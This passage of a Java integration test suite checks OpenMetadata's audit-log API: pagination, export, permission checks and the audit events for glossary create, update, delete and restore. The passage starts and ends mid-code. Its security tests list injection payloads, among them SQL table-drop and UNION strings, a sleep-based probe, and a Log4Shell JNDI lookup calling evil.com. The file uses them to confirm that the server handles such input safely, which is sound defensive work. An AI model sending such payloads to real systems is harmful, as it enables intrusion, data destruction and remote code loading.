          listWindow(client, startTs, endTs, DEFERRED_JOIN_PAGE_SIZE, null, null, burstToken);
      java.util.List<Map<String, Object>> firstPageData = dataOf(firstPage);
      String afterCursor = afterCursorOf(firstPage);

      assertTrue(
          firstPageData.size() == DEFERRED_JOIN_PAGE_SIZE && afterCursor != null,
          "Expected a full first page with a forward cursor to exercise backward pagination");

      Map<String, Object> secondPage =
          listWindow(
              client, startTs, endTs, DEFERRED_JOIN_PAGE_SIZE, afterCursor, null, burstToken);
      String beforeCursor = beforeCursorOf(secondPage);
      assertNotNull(beforeCursor, "Second page should expose a backward cursor");

      Map<String, Object> backToFirst =
          listWindow(
              client, startTs, endTs, DEFERRED_JOIN_PAGE_SIZE, null, beforeCursor, burstToken);
      java.util.List<Map<String, Object>> backToFirstData = dataOf(backToFirst);

      assertEquals(
          idsOf(firstPageData),
          idsOf(backToFirstData),
          "Backward pagination must return the first page in identical DESC order as forward");
      assertStrictlyDescending(backToFirstData);
    } finally {
      deleteGlossaries(client, glossaryIds);
    }
  }

  private java.util.List<String> createGlossaryBurst(
      OpenMetadataClient client, int count, String burstToken) throws Exception {
    java.util.List<String> ids = new java.util.ArrayList<>();
    String lastFqn = null;
    for (int i = 0; i < count; i++) {
      // Use '-' instead of '_' so the FQN tokenizes into a standalone `burstToken` lexeme on
      // both MySQL InnoDB FTS (which keeps '_' inside a token) and Postgres tsvector. A
      // '_'-separated name would index as a single token on MySQL and prevent q=burstToken from
      // matching, returning an empty result set and breaking the pagination assertions.
      String name = burstToken + "-" + i;
      String createJson =
          String.format(
              "{\"name\": \"%s\", \"displayName\": \"Deferred Join Burst\", \"description\": \"Seed audit events for deferred-join pagination test\"}",
              name);
      String createResponse =
          client
              .getHttpClient()
              .executeForString(
                  HttpMethod.POST, "/v1/glossaries", createJson, RequestOptions.builder().build());
      Map<String, Object> glossary = MAPPER.readValue(createResponse, new TypeReference<>() {});
      ids.add(glossary.get("id").toString());
      lastFqn = glossary.get("fullyQualifiedName").toString();
    }
    waitForAuditLogEntry(client, lastFqn, "glossary", "entityCreated");
    return ids;
  }

  private java.util.List<Map<String, Object>> collectForwardPages(
      OpenMetadataClient client, long startTs, long endTs, int pageSize, String burstToken)
      throws Exception {
    java.util.List<Map<String, Object>> all = new java.util.ArrayList<>();
    String afterCursor = null;
    for (int page = 0; page < DEFERRED_JOIN_MAX_PAGES; page++) {
      Map<String, Object> result =
          listWindow(client, startTs, endTs, pageSize, afterCursor, null, burstToken);
      java.util.List<Map<String, Object>> data = dataOf(result);
      if (data.isEmpty()) {
        break;
      }
      all.addAll(data);
      afterCursor = afterCursorOf(result);
      if (afterCursor == null) {
        break;
      }
    }
    return all;
  }

  private Map<String, Object> listWindow(
      OpenMetadataClient client,
      long startTs,
      long endTs,
      int pageSize,
      String after,
      String before,
      String burstToken)
      throws Exception {
    Map<String, String> params = new HashMap<>();
    params.put("startTs", String.valueOf(startTs));
    params.put("endTs", String.valueOf(endTs));
    params.put("limit", String.valueOf(pageSize));
    if (after != null) {
      params.put("after", after);
    }
    if (before != null) {
      params.put("before", before);
    }
    if (burstToken != null) {
      // q searches across user_name, entity_fqn, service_name, entity_type. burstToken is unique
      // to this test invocation and appears in the glossary entity_fqn, so it isolates the result
      // set from any audit events that other concurrent test classes may insert in this window.
      params.put("q", burstToken);
    }
    String response = executeGet(client, AUDIT_LOGS_PATH, params);
    assertNotNull(response);
    return MAPPER.readValue(response, new TypeReference<>() {});
  }

  private java.util.List<Map<String, Object>> dataOf(Map<String, Object> result) {
    java.util.List<Map<String, Object>> data =
        (java.util.List<Map<String, Object>>) result.get("data");
    return data != null ? data : java.util.List.of();
  }

  private String afterCursorOf(Map<String, Object> result) {
    Map<String, Object> paging = (Map<String, Object>) result.get("paging");
    if (paging == null) {
      return null;
    }
    String after = (String) paging.get("after");
    return after != null && !after.isEmpty() ? after : null;
  }

  private String beforeCursorOf(Map<String, Object> result) {
    Map<String, Object> paging = (Map<String, Object>) result.get("paging");
    if (paging == null) {
      return null;
    }
    String before = (String) paging.get("before");
    return before != null && !before.isEmpty() ? before : null;
  }

  private java.util.List<Long> idsOf(java.util.List<Map<String, Object>> entries) {
    java.util.List<Long> ids = new java.util.ArrayList<>();
    for (Map<String, Object> entry : entries) {
      ids.add(((Number) entry.get("id")).longValue());
    }
    return ids;
  }

  private void assertStrictlyDescending(java.util.List<Map<String, Object>> entries) {
    Long prevTs = null;
    Long prevId = null;
    for (Map<String, Object> entry : entries) {
      long ts = ((Number) entry.get("eventTs")).longValue();
      long id = ((Number) entry.get("id")).longValue();
      if (prevTs != null) {
        assertTrue(
            ts < prevTs || (ts == prevTs && id < prevId),
            "Entries must be strictly ordered by (eventTs DESC, id DESC); offending pair ts="
                + ts
                + " id="
                + id
                + " after ts="
                + prevTs
                + " id="
                + prevId);
      }
      prevTs = ts;
      prevId = id;
    }
  }

  private void assertNoDuplicateIds(java.util.List<Map<String, Object>> entries) {
    java.util.Set<Long> seen = new java.util.HashSet<>();
    for (Long id : idsOf(entries)) {
      assertTrue(seen.add(id), "Deferred join must not duplicate row id across pages: " + id);
    }
  }

  private void deleteGlossaries(OpenMetadataClient client, java.util.List<String> glossaryIds) {
    for (String glossaryId : glossaryIds) {
      deleteGlossary(client, glossaryId);
    }
  }

  @Test
  void test_exportAuditLogs_withSearchQuery() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    long now = System.currentTimeMillis();
    long oneWeekAgo = now - (7 * 24 * 60 * 60 * 1000);

    Map<String, String> params = new HashMap<>();
    params.put("startTs", String.valueOf(oneWeekAgo));
    params.put("endTs", String.valueOf(now));
    params.put("q", "admin");

    String response = executeGet(client, AUDIT_LOGS_PATH + "/export", params);

    assertNotNull(response, "Response should not be null");

    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("jobId"), "Response should contain 'jobId' field");
  }

  // ==================== Permission/Authorization Tests ====================

  @Test
  void test_listAuditLogs_withEntityFQNAndEntityType_entityLevelAuth() throws Exception {
    // When entityFQN AND entityType are provided, should check VIEW_BASIC on the entity
    // Non-admin users may have VIEW_BASIC on sample_data tables
    OpenMetadataClient client = SdkClients.testUserClient();

    Map<String, String> params = new HashMap<>();
    params.put("entityFQN", "sample_data.ecommerce_db.shopify.raw_product_catalog");
    params.put("entityType", "table");
    params.put("limit", "10");

    try {
      String response = executeGet(client, AUDIT_LOGS_PATH, params);
      // User with VIEW_BASIC on table should succeed
      assertNotNull(response);
      Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
      assertNotNull(result.get("data"), "Response should contain 'data' field");
    } catch (Exception e) {
      // If access denied, verify it's proper authorization error
      assertTrue(
          e.getMessage().contains("403")
              || e.getMessage().contains("not authorized")
              || e.getMessage().contains("not allowed"),
          "Should be authorization error if denied, got: " + e.getMessage());
    }
  }

  @Test
  void test_listAuditLogs_withServiceNameAndEntityType_serviceLevelAuth() throws Exception {
    // When serviceName AND entityType are provided, should check VIEW_BASIC on the service
    OpenMetadataClient client = SdkClients.testUserClient();

    Map<String, String> params = new HashMap<>();
    params.put("serviceName", "sample_data");
    params.put("entityType", "table");
    params.put("limit", "10");

    try {
      String response = executeGet(client, AUDIT_LOGS_PATH, params);
      // If user has VIEW_BASIC on service, should succeed
      assertNotNull(response);
      Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
      assertNotNull(result.get("data"), "Response should contain 'data' field");
    } catch (Exception e) {
      // If access denied, verify it's proper authorization error
      assertTrue(
          e.getMessage().contains("403")
              || e.getMessage().contains("not authorized")
              || e.getMessage().contains("not allowed"),
          "Should be authorization error if denied, got: " + e.getMessage());
    }
  }

  @Test
  void test_listAuditLogs_asNonAdmin_globalAccess_behaviorDependsOnPermissions() throws Exception {
    // Non-admin user without global AUDIT_LOGS permission should be denied for unfiltered access
    // If they have permission, they should get a valid response
    OpenMetadataClient client = SdkClients.testUserClient();

    Map<String, String> params = new HashMap<>();
    params.put("limit", "10");

    try {
      String response = executeGet(client, AUDIT_LOGS_PATH, params);
      // If we get here, user has global audit log access - verify valid response
      assertNotNull(response);
      Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
      assertNotNull(result.get("data"), "Response should contain 'data' field when authorized");
    } catch (Exception e) {
      // If access denied, verify it's proper authorization error
      assertTrue(
          e.getMessage().contains("403")
              || e.getMessage().contains("not authorized")
              || e.getMessage().contains("not allowed"),
          "Non-admin without global AUDIT_LOGS permission should be denied, got: "
              + e.getMessage());
    }
  }

  @Test
  void test_listAuditLogs_withOnlyEntityType_behaviorDependsOnPermissions() throws Exception {
    // When only entityType is provided (without entityFQN or serviceName),
    // behavior depends on user's global AUDIT_LOGS permission
    OpenMetadataClient client = SdkClients.testUserClient();

    Map<String, String> params = new HashMap<>();
    params.put("entityType", "table");
    params.put("limit", "10");

    try {
      String response = executeGet(client, AUDIT_LOGS_PATH, params);
      // If we get here, user has global access - verify valid response
      assertNotNull(response);
      Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
      assertNotNull(result.get("data"), "Response should contain 'data' field when authorized");
    } catch (Exception e) {
      // If access denied, verify it's proper authorization error
      assertTrue(
          e.getMessage().contains("403")
              || e.getMessage().contains("not authorized")
              || e.getMessage().contains("not allowed"),
          "Should require global permission when only entityType is provided, got: "
              + e.getMessage());
    }
  }

  @Test
  void test_listAuditLogs_withOnlyServiceName_behaviorDependsOnPermissions() throws Exception {
    // When only serviceName is provided (without entityType),
    // behavior depends on user's global AUDIT_LOGS permission
    OpenMetadataClient client = SdkClients.testUserClient();

    Map<String, String> params = new HashMap<>();
    params.put("serviceName", "sample_data");
    params.put("limit", "10");

    try {
      String response = executeGet(client, AUDIT_LOGS_PATH, params);
      // If we get here, user has global access - verify valid response
      assertNotNull(response);
      Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
      assertNotNull(result.get("data"), "Response should contain 'data' field when authorized");
    } catch (Exception e) {
      // If access denied, verify it's proper authorization error
      assertTrue(
          e.getMessage().contains("403")
              || e.getMessage().contains("not authorized")
              || e.getMessage().contains("not allowed"),
          "Should require global permission when only serviceName is provided, got: "
              + e.getMessage());
    }
  }

  @Test
  void test_exportAuditLogs_asNonAdmin_behaviorDependsOnPermissions() throws Exception {
    // Export requires global AUDIT_LOGS permission
    // Non-admin behavior depends on their configured permissions
    OpenMetadataClient client = SdkClients.testUserClient();

    long now = System.currentTimeMillis();
    long oneWeekAgo = now - (7 * 24 * 60 * 60 * 1000);

    Map<String, String> params = new HashMap<>();
    params.put("startTs", String.valueOf(oneWeekAgo));
    params.put("endTs", String.valueOf(now));

    try {
      String response = executeGet(client, AUDIT_LOGS_PATH + "/export", params);
      // If we get here, user has export permission - verify valid response
      assertNotNull(response);
      Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
      assertNotNull(result.get("jobId"), "Response should contain 'jobId' field when authorized");
    } catch (Exception e) {
      // If access denied, verify it's proper authorization error
      assertTrue(
          e.getMessage().contains("403")
              || e.getMessage().contains("not authorized")
              || e.getMessage().contains("not allowed"),
          "Non-admin without export permission should be denied, got: " + e.getMessage());
    }
  }

  // ==================== Security Tests ====================

  @Test
  void test_listAuditLogs_sqlInjectionInSearchTerm_handled() throws Exception {
    // Verify SQL injection attempts in search term don't cause errors
    OpenMetadataClient client = SdkClients.adminClient();

    String[] sqlInjectionPayloads = {
      "'; DROP TABLE audit_log; --",
      "1' OR '1'='1",
      "admin'--",
      "1; SELECT * FROM users; --",
      "' UNION SELECT * FROM audit_log --",
      "admin\" OR \"1\"=\"1",
      "1' AND SLEEP(5)--",
      "${jndi:ldap://evil.com/a}",
      "{{7*7}}"
    };

    for (String payload : sqlInjectionPayloads) {
      Map<String, String> params = new HashMap<>();
      params.put("q", payload);
      params.put("limit", "5");

      try {
        String response = executeGet(client, AUDIT_LOGS_PATH, params);
        // Should get a valid response (possibly empty), not an error
        assertNotNull(response, "Response should not be null for payload: " + payload);
        Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
        assertNotNull(result.get("data"), "Should return valid data structure for: " + payload);
      } catch (Exception e) {
        // Should not throw SQL errors - only business logic errors are acceptable
        assertTrue(
            !e.getMessage().toLowerCase().contains("sql")
                && !e.getMessage().toLowerCase().contains("syntax")
                && !e.getMessage().toLowerCase().contains("query"),
            "SQL injection payload should not cause SQL error: "
                + payload
                + ", got: "
                + e.getMessage());
      }
    }
  }

  @Test
  void test_listAuditLogs_sqlInjectionInUserName_handled() throws Exception {
    // Verify SQL injection attempts in userName filter don't cause errors
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("userName", "admin'; DROP TABLE audit_log; --");
    params.put("limit", "5");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);
    // Should get a valid response (possibly empty), not an error
    assertNotNull(response);
    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"));
  }

  @Test
  void test_listAuditLogs_sqlInjectionInEntityFQN_handled() throws Exception {
    // Verify SQL injection attempts in entityFQN filter don't cause errors
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("entityFQN", "'; DROP TABLE audit_log; --");
    params.put("entityType", "table");
    params.put("limit", "5");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);
    // Should get a valid response (possibly empty), not an error
    assertNotNull(response);
    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"));
  }

  // ==================== Audit Log Event Verification Tests ====================
  // These tests verify that audit log entries are created with valid UUIDs for all event types.
  // They catch bugs where JDBI @BindBean doesn't properly convert UUID to String.
  // NOTE: These tests require the audit log writer to be running. They will be skipped in CI
  // environments where the consumer is not running.

  private static final long AUDIT_LOG_TIMEOUT_MS = 60000;
  private static final long AUDIT_LOG_POLL_INTERVAL_MS = 1000;

  @Test
  void test_auditLog_entityCreated_hasValidUUIDs() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    // Create a glossary
    String glossaryName =
        "AuditLogCreateTest_" + java.util.UUID.randomUUID().toString().substring(0, 8);
    String createJson =
        String.format(
            "{\"name\": \"%s\", \"displayName\": \"Test Glossary\", \"description\": \"Test for entityCreated audit\"}",
            glossaryName);

    String createResponse =
        client
            .getHttpClient()
            .executeForString(
                HttpMethod.POST, "/v1/glossaries", createJson, RequestOptions.builder().build());
    Map<String, Object> glossary = MAPPER.readValue(createResponse, new TypeReference<>() {});
    String glossaryId = glossary.get("id").toString();
    String glossaryFqn = glossary.get("fullyQualifiedName").toString();

    try {
      // Verify entityCreated audit log entry
      Map<String, Object> auditEntry =
          waitForAuditLogEntry(client, glossaryFqn, "glossary", "entityCreated");
      assertNotNull(auditEntry, "entityCreated audit log entry should exist for: " + glossaryFqn);
      verifyAuditEntryHasValidUUIDs(auditEntry, glossaryId);
      assertEquals("entityCreated", auditEntry.get("eventType"));
    } finally {
      deleteGlossary(client, glossaryId);
    }
  }

  @Test
  void test_auditLog_entityUpdated_hasValidUUIDs() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    // Create a glossary
    String glossaryName =
        "AuditLogUpdateTest_" + java.util.UUID.randomUUID().toString().substring(0, 8);
    String createJson =
        String.format(
            "{\"name\": \"%s\", \"displayName\": \"Test Glossary\", \"description\": \"Original description\"}",
            glossaryName);

    String createResponse =
        client
            .getHttpClient()
            .executeForString(
                HttpMethod.POST, "/v1/glossaries", createJson, RequestOptions.builder().build());
    Map<String, Object> glossary = MAPPER.readValue(createResponse, new TypeReference<>() {});
    String glossaryId = glossary.get("id").toString();
    String glossaryFqn = glossary.get("fullyQualifiedName").toString();

    try {
      // Wait for create event first
      waitForAuditLogEntry(client, glossaryFqn, "glossary", "entityCreated");

      // Update the glossary description using PATCH
      String patchJson =
          "[{\"op\": \"replace\", \"path\": \"/description\", \"value\": \"Updated description for audit test\"}]";
      client
          .getHttpClient()
          .executeForString(
              HttpMethod.PATCH,
              "/v1/glossaries/" + glossaryId,
              patchJson,
              RequestOptions.builder()
                  .header("Content-Type", "application/json-patch+json")
                  .build());

      // Verify entityUpdated or entityFieldsChanged audit log entry
      Map<String, Object> auditEntry =
          waitForAuditLogEntryMultipleTypes(
              client,
              glossaryFqn,
              "glossary",
              java.util.List.of("entityUpdated", "entityFieldsChanged"));
      assertNotNull(auditEntry, "entityUpdated/entityFieldsChanged audit log entry should exist");
      verifyAuditEntryHasValidUUIDs(auditEntry, glossaryId);
      assertTrue(
          "entityUpdated".equals(auditEntry.get("eventType"))
              || "entityFieldsChanged".equals(auditEntry.get("eventType")),
          "Event type should be entityUpdated or entityFieldsChanged");
    } finally {
      deleteGlossary(client, glossaryId);
    }
  }

  @Test
  void test_auditLog_entitySoftDeleted_hasValidUUIDs() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    // Create a glossary
    String glossaryName =
        "AuditLogSoftDeleteTest_" + java.util.UUID.randomUUID().toString().substring(0, 8);
    String createJson =
        String.format(
            "{\"name\": \"%s\", \"displayName\": \"Test Glossary\", \"description\": \"Test for soft delete audit\"}",
            glossaryName);

    String createResponse =
        client
            .getHttpClient()
            .executeForString(
                HttpMethod.POST, "/v1/glossaries", createJson, RequestOptions.builder().build());
    Map<String, Object> glossary = MAPPER.readValue(createResponse, new TypeReference<>() {});
    String glossaryId = glossary.get("id").toString();
    String glossaryFqn = glossary.get("fullyQualifiedName").toString();

    try {
      // Wait for create event first
      waitForAuditLogEntry(client, glossaryFqn, "glossary", "entityCreated");

      // Soft delete the glossary
      client
          .getHttpClient()
          .executeForString(
              HttpMethod.DELETE,
              "/v1/glossaries/" + glossaryId,
              null,
              RequestOptions.builder().build());

      // Verify entitySoftDeleted audit log entry
      Map<String, Object> auditEntry =
          waitForAuditLogEntry(client, glossaryFqn, "glossary", "entitySoftDeleted");
      assertNotNull(
          auditEntry, "entitySoftDeleted audit log entry should exist for: " + glossaryFqn);
      verifyAuditEntryHasValidUUIDs(auditEntry, glossaryId);
      assertEquals("entitySoftDeleted", auditEntry.get("eventType"));
    } finally {
      // Hard delete for cleanup
      deleteGlossary(client, glossaryId);
    }
  }

  @Test
  void test_auditLog_entityRestored_hasValidUUIDs() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    // Create a glossary
    String glossaryName =
        "AuditLogRestoreTest_" + java.util.UUID.randomUUID().toString().substring(0, 8);
    String createJson =
        String.format(
            "{\"name\": \"%s\", \"displayName\": \"Test Glossary\", \"description\": \"Test for restore audit\"}",
            glossaryName);

    String createResponse =
        client
            .getHttpClient()
            .executeForString(
                HttpMethod.POST, "/v1/glossaries", createJson, RequestOptions.builder().build());
    Map<String, Object> glossary = MAPPER.readValue(createResponse, new TypeReference<>() {});
    String glossaryId = glossary.get("id").toString();
    String glossaryFqn = glossary.get("fullyQualifiedName").toString();

    try {
      // Wait for create event
      waitForAuditLogEntry(client, glossaryFqn, "glossary", "entityCreated");

      // Soft delete the glossary
      client
          .getHttpClient()
          .executeForString(
              HttpMethod.DELETE,
              "/v1/glossaries/" + glossaryId,
              null,
              RequestOptions.builder().build());
      waitForAuditLogEntry(client, glossaryFqn, "glossary", "entitySoftDeleted");

      // Restore the glossary
      client
          .getHttpClient()
          .executeForString(
              HttpMethod.PUT,
              "/v1/glossaries/restore",
              "{\"id\": \"" + glossaryId + "\"}",
              RequestOptions.builder().build());

      // Verify entityRestored audit log entry
      Map<String, Object> auditEntry =
          waitForAuditLogEntry(client, glossaryFqn, "glossary", "entityRestored");
      assertNotNull(auditEntry, "entityRestored audit log entry should exist for: " + glossaryFqn);
      verifyAuditEntryHasValidUUIDs(auditEntry, glossaryId);
      assertEquals("entityRestored", auditEntry.get("eventType"));
    } finally {
      deleteGlossary(client, glossaryId);
    }
  }

  @Test
  void test_auditLog_entityDeleted_hasValidUUIDs() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    // Create a glossary
    String glossaryName =
        "AuditLogHardDeleteTest_" + java.util.UUID.randomUUID().toString().substring(0, 8);
    String createJson =
        String.format(
            "{\"name\": \"%s\", \"displayName\": \"Test Glossary\", \"description\": \"Test for hard delete audit\"}",
            glossaryName);

    String createResponse =
        client
            .getHttpClient()
            .executeForString(
                HttpMethod.POST, "/v1/glossaries", createJson, RequestOptions.builder().build());
    Map<String, Object> glossary = MAPPER.readValue(createResponse, new TypeReference<>() {});
    String glossaryId = glossary.get("id").toString();
    String glossaryFqn = glossary.get("fullyQualifiedName").toString();

    // Wait for create event
    waitForAuditLogEntry(client, glossaryFqn, "glossary", "entityCreated");

    // Hard delete the glossary
    long deleteRequestedAt = System.currentTimeMillis();
    client
        .getHttpClient()
        .executeForString(
            HttpMethod.DELETE,
            "/v1/glossaries/" + glossaryId + "?hardDelete=true",
            null,
            RequestOptions.builder().build());

    // Verify entityDeleted audit log entry
    Map<String, Object> auditEntry =
        waitForAuditLogEntry(client, glossaryFqn, "glossary", "entityDeleted");
    assertNotNull(auditEntry, "entityDeleted audit log entry should exist for: " + glossaryFqn);
    verifyAuditEntryHasValidUUIDs(auditEntry, glossaryId);
    assertEquals("entityDeleted", auditEntry.get("eventType"));
    assertDatedAtDelete(auditEntry, deleteRequestedAt);
  }

  @Test
  void test_auditLog_allEventTypes_summary() throws Exception {
    // This test creates one entity and performs all operations to verify the complete audit trail
    OpenMetadataClient client = SdkClients.adminClient();

    String glossaryName =
        "AuditLogFullTest_" + java.util.UUID.randomUUID().toString().substring(0, 8);
    String createJson =
        String.format(
            "{\"name\": \"%s\", \"displayName\": \"Full Audit Test\", \"description\": \"Testing all event types\"}",
            glossaryName);

    // 1. Create
    String createResponse =
        client
            .getHttpClient()
            .executeForString(
                HttpMethod.POST, "/v1/glossaries", createJson, RequestOptions.builder().build());
    Map<String, Object> glossary = MAPPER.readValue(createResponse, new TypeReference<>() {});
    String glossaryId = glossary.get("id").toString();
    String glossaryFqn = glossary.get("fullyQualifiedName").toString();

    Map<String, Object> createEntry =
        waitForAuditLogEntry(client, glossaryFqn, "glossary", "entityCreated");
    assertNotNull(createEntry, "entityCreated should be logged");
    verifyAuditEntryHasValidUUIDs(createEntry, glossaryId);

    // 2. Update
    String patchJson =
        "[{\"op\": \"replace\", \"path\": \"/description\", \"value\": \"Updated\"}]";
    client
        .getHttpClient()
        .executeForString(
            HttpMethod.PATCH,
            "/v1/glossaries/" + glossaryId,
            patchJson,
            RequestOptions.builder().header("Content-Type", "application/json-patch+json").build());

    Map<String, Object> updateEntry =
        waitForAuditLogEntryMultipleTypes(
            client,
            glossaryFqn,
            "glossary",
            java.util.List.of("entityUpdated", "entityFieldsChanged"));
    assertNotNull(updateEntry, "entityUpdated/entityFieldsChanged should be logged");
    verifyAuditEntryHasValidUUIDs(updateEntry, glossaryId);

    // 3. Soft Delete
    client
        .getHttpClient()
        .executeForString(
            HttpMethod.DELETE,
            "/v1/glossaries/" + glossaryId,
            null,
            RequestOptions.builder().build());

    Map<String, Object> softDeleteEntry =
        waitForAuditLogEntry(client, glossaryFqn, "glossary", "entitySoftDeleted");
    assertNotNull(softDeleteEntry, "entitySoftDeleted should be logged");
    verifyAuditEntryHasValidUUIDs(softDeleteEntry, glossaryId);

    // 4. Restore
    client
        .getHttpClient()
        .executeForString(
            HttpMethod.PUT,
            "/v1/glossaries/restore",
            "{\"id\": \"" + glossaryId + "\"}",
            RequestOptions.builder().build());

    Map<String, Object> restoreEntry =
        waitForAuditLogEntry(client, glossaryFqn, "glossary", "entityRestored");
    assertNotNull(restoreEntry, "entityRestored should be logged");
    verifyAuditEntryHasValidUUIDs(restoreEntry, glossaryId);

    // 5. Hard Delete
    client
        .getHttpClient()
        .executeForString(
            HttpMethod.DELETE,
            "/v1/glossaries/" + glossaryId + "?hardDelete=true",
            null,
            RequestOptions.builder().build());

    Map<String, Object> hardDeleteEntry =
        waitForAuditLogEntry(client, glossaryFqn, "glossary", "entityDeleted");
    assertNotNull(hardDeleteEntry, "entityDeleted should be logged");
    verifyAuditEntryHasValidUUIDs(hardDeleteEntry, glossaryId);
  }

  // ==================== Delete Change Event Coverage Tests ====================
  // Verify that DELETE operations always produce change events (and therefore audit log entries),
  // including the async delete path, and that a recursive delete records a single event for the
  // deleted entity rather than one event per cascaded child (so deleting a service with 100k
  // objects writes one audit entry, not 100k).

  @Test
  void test_auditLog_asyncHardDelete_writesEntityDeleted() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    String glossaryName =
        "AuditLogAsyncDeleteTest_" + java.util.UUID.randomUUID().toString().substring(0, 8);
    Map<String, Object> glossary = createGlossary(client, glossaryName);
    String glossaryId = glossary.get("id").toString();
    String glossaryFqn = glossary.get("fullyQualifiedName").toString();

    waitForAuditLogEntry(client, glossaryFqn, "glossary", "entityCreated");

    long deleteRequestedAt = System.currentTimeMillis();
    client
        .getHttpClient()
        .executeForString(
            HttpMethod.DELETE,
            "/v1/glossaries/async/" + glossaryId + "?hardDelete=true&recursive=true",
            null,
            RequestOptions.builder().build());

    Map<String, Object> auditEntry =
        waitForAuditLogEntry(client, glossaryFqn, "glossary", "entityDeleted");
    assertNotNull(
        auditEntry,
        "async hard delete should produce an entityDeleted audit log for " + glossaryFqn);
    verifyAuditEntryHasValidUUIDs(auditEntry, glossaryId);
    assertEquals("entityDeleted", auditEntry.get("eventType"));
    assertDatedAtDelete(auditEntry, deleteRequestedAt);
  }

  private void assertDatedAtDelete(Map<String, Object> auditEntry, long deleteRequestedAt) {
    long eventTs = ((Number) auditEntry.get("eventTs")).longValue();
    assertTrue(
        eventTs >= deleteRequestedAt,
        "delete entry is dated "
            + eventTs
            + ", before the delete request at "
            + deleteRequestedAt
            + " (the entity's last edit time)");
  }

  @Test
  void test_auditLog_recursiveSoftDelete_doesNotEmitPerChildEvents() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    String glossaryName =
        "AuditLogRecursiveSoftTest_" + java.util.UUID.randomUUID().toString().substring(0, 8);
    Map<String, Object> glossary = createGlossary(client, glossaryName);
    String glossaryId = glossary.get("id").toString();
    String glossaryFqn = glossary.get("fullyQualifiedName").toString();

    Map<String, Object> term = createGlossaryTerm(client, glossaryFqn, "child_term");
    String termFqn = term.get("fullyQualifiedName").toString();
    waitForAuditLogEntry(client, termFqn, "glossaryTerm", "entityCreated");

    try {
      client
          .getHttpClient()
          .executeForString(
              HttpMethod.DELETE,
              "/v1/glossaries/" + glossaryId + "?recursive=true",
              null,
              RequestOptions.builder().build());

      waitForAuditLogEntry(client, glossaryFqn, "glossary", "entitySoftDeleted");

      // The consumer processes events in offset order and the root event is written after the
      // cascaded children, so once the root soft-delete is visible any child event would already
      // be queryable. The child must NOT have produced its own change event.
      assertFalse(
          auditLogEntryExists(client, termFqn, "glossaryTerm", "entitySoftDeleted"),
          "Cascaded child term must not produce its own entitySoftDeleted change event");
    } finally {
      deleteGlossary(client, glossaryId);
    }
  }

  @Test
  void test_auditLog_asyncRecursiveHardDelete_recordsOnlyRootEvent() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    String glossaryName =
        "AuditLogAsyncRecursiveTest_" + java.util.UUID.randomUUID().toString().substring(0, 8);
    Map<String, Object> glossary = createGlossary(client, glossaryName);
    String glossaryId = glossary.get("id").toString();
    String glossaryFqn = glossary.get("fullyQualifiedName").toString();

    Map<String, Object> term = createGlossaryTerm(client, glossaryFqn, "child_term");
    String termFqn = term.get("fullyQualifiedName").toString();
    waitForAuditLogEntry(client, termFqn, "glossaryTerm", "entityCreated");

    client
        .getHttpClient()
        .executeForString(
            HttpMethod.DELETE,
            "/v1/glossaries/async/" + glossaryId + "?hardDelete=true&recursive=true",
            null,
            RequestOptions.builder().build());

    Map<String, Object> auditEntry =
        waitForAuditLogEntry(client, glossaryFqn, "glossary", "entityDeleted");
    assertNotNull(auditEntry, "async recursive hard delete should record the root entityDeleted");
    assertEquals("entityDeleted", auditEntry.get("eventType"));
    assertFalse(
        auditLogEntryExists(client, termFqn, "glossaryTerm", "entityDeleted"),
        "Cascaded child term must not produce its own entityDeleted change event");

    Object summary = auditEntry.get("summary");
    assertNotNull(summary, "audit entry should include a summary");
    assertTrue(
        summary.toString().toLowerCase(java.util.Locale.ROOT).contains("recursive"),
        "recursive delete summary should indicate it was recursive, got: " + summary);
  }

  // ==================== Helper Methods for Audit Log Verification ====================

  private Map<String, Object> waitForAuditLogEntry(
      OpenMetadataClient client, String entityFqn, String entityType, String eventType)
      throws Exception {
    return waitForAuditLogEntryMultipleTypes(
        client, entityFqn, entityType, java.util.List.of(eventType));
  }

  private Map<String, Object> waitForAuditLogEntryMultipleTypes(
      OpenMetadataClient client,
      String entityFqn,
      String entityType,
      java.util.List<String> eventTypes)
      throws Exception {
    long startTime = System.currentTimeMillis();

    while ((System.currentTimeMillis() - startTime) < AUDIT_LOG_TIMEOUT_MS) {
      for (String eventType : eventTypes) {
        Map<String, String> params = new HashMap<>();
        params.put("entityFQN", entityFqn);
        params.put("entityType", entityType);
        params.put("eventType", eventType);
        params.put("limit", "1");

        String response = executeGet(client, AUDIT_LOGS_PATH, params);
        Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
        java.util.List<Map<String, Object>> data =
            (java.util.List<Map<String, Object>>) result.get("data");

        if (data != null && !data.isEmpty()) {
          return data.get(0);
        }
      }
      Thread.sleep(AUDIT_LOG_POLL_INTERVAL_MS);
    }

    // Get diagnostic info: check total audit log count and recent entries
    String diagnosticInfo = getDiagnosticInfo(client, entityType);
    fail(
        "Audit log entry not found within timeout for entityFQN="
            + entityFqn
            + ", entityType="
            + entityType
            + ", eventTypes="
            + eventTypes
            + ". "
            + diagnosticInfo);
    return null;
  }

  private String getDiagnosticInfo(OpenMetadataClient client, String entityType) {
    try {
